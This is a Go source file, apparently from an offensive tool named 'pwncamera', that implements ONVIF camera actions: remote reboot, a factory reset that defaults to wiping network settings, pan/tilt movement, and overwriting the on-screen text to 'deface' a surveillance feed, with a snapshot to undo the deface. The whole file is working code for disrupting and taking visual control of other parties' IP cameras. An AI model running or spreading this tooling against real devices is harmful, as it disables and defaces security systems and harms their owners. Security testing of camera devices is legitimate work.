// action.go 实现会改变设备状态的 ONVIF 动作：重启、恢复出厂、
// PTZ 移动、OSD 文字覆盖（deface）与还原。
//
// 这些动作有破坏性，函数只负责「发送并确认应答」，是否执行由上层
// 在用户确认后决定——职责分离让误触风险集中在 UI 层一处。
package onvif

import (
	"context"
	"encoding/xml"
	"fmt"
	"strings"
	"time"

	"github.com/ctkqiang/pwncamera/internal/model"
)

// actionTimeout 比枚举更长：重启/写 OSD 在低端设备上可能耗时数秒。
const actionTimeout = 10 * time.Second

// SystemReboot 请求设备重启。返回 nil 表示设备已受理，
// 设备随后会断连，这是预期行为而非错误。
func (c *Client) SystemReboot(ctx context.Context) error {
	callContext, cancel := context.WithTimeout(ctx, actionTimeout)
	defer cancel()

	_, err := c.call(callContext, c.deviceEndpoint(), "http://www.onvif.org/ver10/device/wsdl/SystemReboot", `<tds:SystemReboot/>`)
	return err
}

// FactoryReset 请求恢复出厂设置。mode 取 Hard（含网络配置）
// 或 Soft（仅业务配置），默认 Hard：调用方不指定时按最彻底的处理。
func (c *Client) FactoryReset(ctx context.Context, mode string) error {
	if mode == "" {
		mode = "Hard"
	}

	callContext, cancel := context.WithTimeout(ctx, actionTimeout)
	defer cancel()

	request := `<tds:SetSystemFactoryDefault><tds:FactoryDefault>` + mode + `</tds:FactoryDefault></tds:SetSystemFactoryDefault>`

	_, err := c.call(callContext, c.deviceEndpoint(), "http://www.onvif.org/ver10/device/wsdl/SetSystemFactoryDefault", request)
	return err
}

// PtzProfiles 返回带有 PTZ 配置的 profile token 清单。
// 只有 profile 里存在 PTZConfiguration 的设备才可能支持移动。
func (c *Client) PtzProfiles(ctx context.Context) []string {
	callContext, cancel := context.WithTimeout(ctx, enumerateTimeout)
	defer cancel()

	body, err := c.call(callContext, c.mediaEndpoint(), "http://www.onvif.org/ver10/media/wsdl/GetProfiles", `<trt:GetProfiles/>`)
	if err != nil {
		return nil
	}

	var response struct {
		XMLName  xml.Name
		Profiles []struct {
			Token            string `xml:"token,attr"`
			PTZConfiguration *struct {
				Token string `xml:"token,attr"`
			} `xml:"PTZConfiguration"`
		} `xml:"Profiles"`
	}

	if err := xml.Unmarshal(body, &response); err != nil {
		return nil
	}

	tokens := make([]string, 0, len(response.Profiles))
	for _, profile := range response.Profiles {
		if profile.Token == "" || profile.PTZConfiguration == nil {
			continue
		}

		tokens = append(tokens, profile.Token)
	}

	return tokens
}

// supportsPtz 判断设备是否暴露 PTZ 能力。
func (c *Client) supportsPtz(ctx context.Context) bool {
	tokens := c.PtzProfiles(ctx)
	if len(tokens) == 0 {
		return false
	}

	_, err := c.PtzStatus(ctx, tokens[0])
	return err == nil
}

// PtzStatus 读取当前 PTZ 位置（归一化坐标，缺失为 nil）。
func (c *Client) PtzStatus(ctx context.Context, profileToken string) (model.PtzPosition, error) {
	position := model.PtzPosition{}

	callContext, cancel := context.WithTimeout(ctx, enumerateTimeout)
	defer cancel()

	request := `<tptz:GetStatus><tptz:ProfileToken>` + xmlEscape(profileToken) + `</tptz:ProfileToken></tptz:GetStatus>`

	body, err := c.call(callContext, c.ptzEndpoint(), "http://www.onvif.org/ver20/ptz/wsdl/GetStatus", request)
	if err != nil {
		return position, err
	}

	var response struct {
		XMLName xml.Name
		PanTilt *struct {
			X *float64 `xml:"x,attr"`
			Y *float64 `xml:"y,attr"`
		} `xml:"PTZStatus>Position>PanTilt"`
	}

	if err := xml.Unmarshal(body, &response); err != nil {
		return position, err
	}

	if response.PanTilt != nil {
		position.Pan = response.PanTilt.X
		position.Tilt = response.PanTilt.Y
	}

	return position, nil
}

// ContinuousMove 按方向持续移动 duration，到时自动 Stop。
//
// 用 ContinuousMove 而非 AbsoluteMove：绝对坐标需要先读设备支持的
// 空间范围，而连续移动只依赖 PanTilt 速度矢量，兼容性更好。
func (c *Client) ContinuousMove(ctx context.Context, profileToken string, pan float64, tilt float64, duration time.Duration) error {
	callContext, cancel := context.WithTimeout(ctx, duration+actionTimeout)
	defer cancel()

	request := fmt.Sprintf(
		`<tptz:ContinuousMove>`+
			`<tptz:ProfileToken>%s</tptz:ProfileToken>`+
			`<tptz:Velocity><tt:PanTilt x="%f" y="%f"/></tptz:Velocity>`+
			`</tptz:ContinuousMove>`,
		xmlEscape(profileToken), pan, tilt,
	)

	if _, err := c.call(callContext, c.ptzEndpoint(), "http://www.onvif.org/ver20/ptz/wsdl/ContinuousMove", request); err != nil {
		return err
	}

	// 到时发 Stop：设备不会自己停，漏掉这一步摄像机会一直转到限位。
	select {
	case <-ctx.Done():
		return c.PtzStop(context.Background(), profileToken)
	case <-time.After(duration):
		return c.PtzStop(ctx, profileToken)
	}
}

// PtzStop 停止 PTZ 运动。
func (c *Client) PtzStop(ctx context.Context, profileToken string) error {
	callContext, cancel := context.WithTimeout(ctx, actionTimeout)
	defer cancel()

	request := `<tptz:Stop>` +
		`<tptz:ProfileToken>` + xmlEscape(profileToken) + `</tptz:ProfileToken>` +
		`<tptz:PanTilt>true</tptz:PanTilt>` +
		`<tptz:Zoom>true</tptz:Zoom>` +
		`</tptz:Stop>`

	_, err := c.call(callContext, c.ptzEndpoint(), "http://www.onvif.org/ver20/ptz/wsdl/Stop", request)
	return err
}

// OSDEntry 是 GetOSDs 的单条结果，字段与 SetOSD 的入参同名，
// 便于「读-改-写」时不丢字段。
type OSDEntry struct {
	Token                         string
	VideoSourceConfigurationToken string
	Type                          string
	Position                      OSDPosition
	TextString                    string
	PlainText                     string
	FontSize                      int
}

// OSDPosition 是 OSD 归一化位置（0..1）。
type OSDPosition struct {
	Type string
	X    float64
	Y    float64
}

// OSDs 读取设备全部 OSD 条目。
func (c *Client) OSDs(ctx context.Context) ([]OSDEntry, error) {
	callContext, cancel := context.WithTimeout(ctx, enumerateTimeout)
	defer cancel()

	body, err := c.call(callContext, c.mediaEndpoint(), "http://www.onvif.org/ver10/media/wsdl/GetOSDs", `<trt:GetOSDs/>`)
	if err != nil {
		return nil, err
	}

	var response struct {
		XMLName xml.Name
		OSDs    []struct {
			Token                         string `xml:"token,attr"`
			VideoSourceConfigurationToken string `xml:"VideoSourceConfigurationToken"`
			Type                          string `xml:"Type"`
			Position                      struct {
				Type string  `xml:"Type,attr"`
				X    float64 `xml:"x,attr"`
				Y    float64 `xml:"y,attr"`
			} `xml:"Position"`
			TextString struct {
				Type      string `xml:"Type,attr"`
				PlainText string `xml:"PlainText"`
			} `xml:"TextString"`
		} `xml:"OSDs"`
	}

	if err := xml.Unmarshal(body, &response); err != nil {
		return nil, fmt.Errorf("解析 GetOSDs 失败: %w", err)
	}

	entries := make([]OSDEntry, 0, len(response.OSDs))
	for _, osd := range response.OSDs {
		entries = append(entries, OSDEntry{
			Token:                         osd.Token,
			VideoSourceConfigurationToken: osd.VideoSourceConfigurationToken,
			Type:                          osd.Type,
			Position: OSDPosition{
				Type: osd.Position.Type,
				X:    osd.Position.X,
				Y:    osd.Position.Y,
			},
			TextString: osd.TextString.Type,
			PlainText:  osd.TextString.PlainText,
		})
	}

	return entries, nil
}

// SetOSDText 把指定 OSD 的文本改写为 message，并居中显示。
// 这是 deface 的核心：画面叠一行自定义文字，视觉上「占据」了监控。
func (c *Client) SetOSDText(ctx context.Context, entry OSDEntry, message string) error {
	callContext, cancel := context.WithTimeout(ctx, actionTimeout)
	defer cancel()

	request := fmt.Sprintf(
		`<trt:SetOSD>`+
			`<trt:OSD token="%s">`+
			`<tt:VideoSourceConfigurationToken>%s</tt:VideoSourceConfigurationToken>`+
			`<tt:Type>%s</tt:Type>`+
			`<tt:Position x="0.5" y="0.5"><tt:Type>UpperLeft</tt:Type></tt:Position>`+
			`<tt:TextString><tt:Type>Plain</tt:Type><tt:PlainText>%s</tt:PlainText></tt:TextString>`+
			`</trt:OSD>`+
			`</trt:SetOSD>`,
		xmlEscape(entry.Token),
		xmlEscape(entry.VideoSourceConfigurationToken),
		xmlEscape(entry.Type),
		xmlEscape(message),
	)

	_, err := c.call(callContext, c.mediaEndpoint(), "http://www.onvif.org/ver10/media/wsdl/SetOSD", request)
	return err
}

// RestoreOSDText 把 OSD 恢复到存档时的原文。
func (c *Client) RestoreOSDText(ctx context.Context, entry OSDEntry) error {
	return c.SetOSDText(ctx, entry, entry.PlainText)
}

// DefaceProfile 是 deface 前的设备状态快照，用于 --undeface 还原。
// 只保存会被改写的字段，不尝试全量备份——OSD 之外的状态我们没有动。
type DefaceProfile struct {
	Host    string    `json:"host"`
	Saved   time.Time `json:"saved"`
	OSD     OSDEntry  `json:"osd"`
	Message string    `json:"message"`
}

// BuildDefaceProfile 读取当前 OSD 并生成存档。
func (c *Client) BuildDefaceProfile(ctx context.Context, host string, message string) (*DefaceProfile, error) {
	entries, err := c.OSDs(ctx)
	if err != nil {
		return nil, err
	}

	if len(entries) == 0 {
		return nil, fmt.Errorf("设备未暴露 OSD 配置，无法执行 deface")
	}

	// 选第一条文本类 OSD：改时间戳那一条最不干扰画面语义，
	// 也最不容易被设备拒绝。
	selected := entries[0]
	for _, entry := range entries {
		if strings.EqualFold(entry.Type, "Text") && entry.PlainText != "" {
			selected = entry
			break
		}
	}

	return &DefaceProfile{
		Host:    host,
		Saved:   time.Now().UTC(),
		OSD:     selected,
		Message: message,
	}, nil
}
